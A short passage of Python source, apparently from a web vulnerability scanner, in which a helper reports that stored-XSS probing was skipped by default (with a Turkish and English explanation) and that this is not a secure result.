                    affected_url=target,
                ))

        return result

    @staticmethod
    def _stored_not_executed(target: str, detail: str) -> Finding:
        return not_executed_finding(
            STORED_NOT_EXECUTED_TITLE, target,
            f"kalıcı uygulama durumuna test değeri yazılmaz; stored yoklamaları varsayılan olarak kapalı | {detail}",
            "Stored-XSS probing submits markers and payloads that the application persists (comments, "
            "profiles, messages) and that real users may later view, so it is disabled in default scans. "
            "Stored XSS was not assessed; this is not a SECURE result.",
        )
